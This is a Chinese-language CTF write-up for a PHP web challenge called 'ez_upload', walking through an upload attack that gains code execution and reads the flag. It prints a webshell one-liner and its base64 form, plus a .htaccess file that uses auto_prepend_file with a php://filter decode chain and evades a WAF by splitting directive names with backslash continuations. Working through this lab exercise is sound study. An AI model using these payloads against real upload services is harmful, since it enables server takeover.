---
title: ez_upload
categories:
  - 2026极客
  - Web
tags:
  - PHP
  - 文件上传
  - .htaccess
description: web 中等
abbrlink: f6fcf0b6
date: 2026-12-21 12:40:00
---

<!-- more -->

## 1. 上传测试

- 先上传最简单的一句话木马，`<` 被 ban，没有等效的替代方法
- 页面没有文件包含入口，图片马也走不通
- 抓包看检测方式，文件内容以原始二进制流提交，没有可利用的点
- 换思路，上传 `.htaccess` 改当前目录的 PHP 配置，以base64编码的形式去读文本马

## 2. .htaccess 配置

- 用 `php_value` 设置 `auto_prepend_file`，让请求 `shell.txt` 时先自动包含它
- 包含路径用 `php://filter/convert.base64-decode/resource=shell.txt`，把 `shell.txt` 按 base64 解码后执行
- 再加 `AddType application/x-httpd-php .txt`，让 `.txt` 按 PHP 解析
- 第一次上传的内容：

```apache
AddType application/x-httpd-php .txt
php_value auto_prepend_file "php://filter/convert.base64-decode/resource=shell.txt"
```

- 被 WAF 拦截：`[WAF 拦截] 检测到 php_value 敏感配置指令，上传被拒绝！`

![WAF 拦截 .htaccess](01-waf-block.png)

- 访问一个不存在的目录得到服务器版本：`Apache/2.4.54 (Debian)`

![Apache 版本](02-apache-version.png)

- 查该版本 `.htaccess` 的 WAF 绕过：`\` 可以续行拼接上下两行，用来拆分敏感指令
- 把 `php_value` 拆开后通过，`auto_prepend_file` 仍被拦，同样拆开，上传成功
- 最终内容：

```apache
AddType application/x-httpd-php .txt
php_val\
ue auto_prepend_\
file "php://filter/convert.base64-decode/resource=shell.txt"
```

## 3. 写马与触发

- 一句话木马：`<?php @eval($_POST['Q']); ?>`
- base64 编码后为 `PD9waHAgQGV2YWwoJF9QT1NUWydRJ10pOyA/Pg==`，保存为 `shell.txt` 上传
- 返回“上传成功！文件保存于：uploads/shell.txt”

![上传 shell.txt 成功](03-upload-shell-txt.png)

- 访问 `/uploads/shell.txt`，POST `Q=system('cat /flag');`
- `shell.txt` 按 PHP 解析，`auto_prepend_file` 先解码并执行木马拿到 flag，后面再输出文件里的 base64 原文
- 拿到 flag

![拿到 flag](04-get-flag.png)

`SYC{eae7388e-e6f9-462b-a1e9-9574ca4cf0cb}`

## 4. 补充

- 官方 wp 用 `AddType` 是冗余的：题目不拦 `.php` 后缀，木马直接存成 `.php` 也会被 `auto_prepend_file` 包含执行，不需要 `AddType`，已验证可行
- `data://` 写一次性木马失败：`allow_url_include=0`
- `.htaccess` 只能改目录级 `php_value`，改不了 `system` 级配置，所以无法将 `allow_url_include=0` 改为 1
- `php://filter` 是 PHP 内部流过滤器，包含本地文件，不受 `allow_url_include` 影响
- `allow_url_fopen` 关闭影响 `data`/`http`/`https`/`ftp`，`file`/`php`/`zip` 不受影响
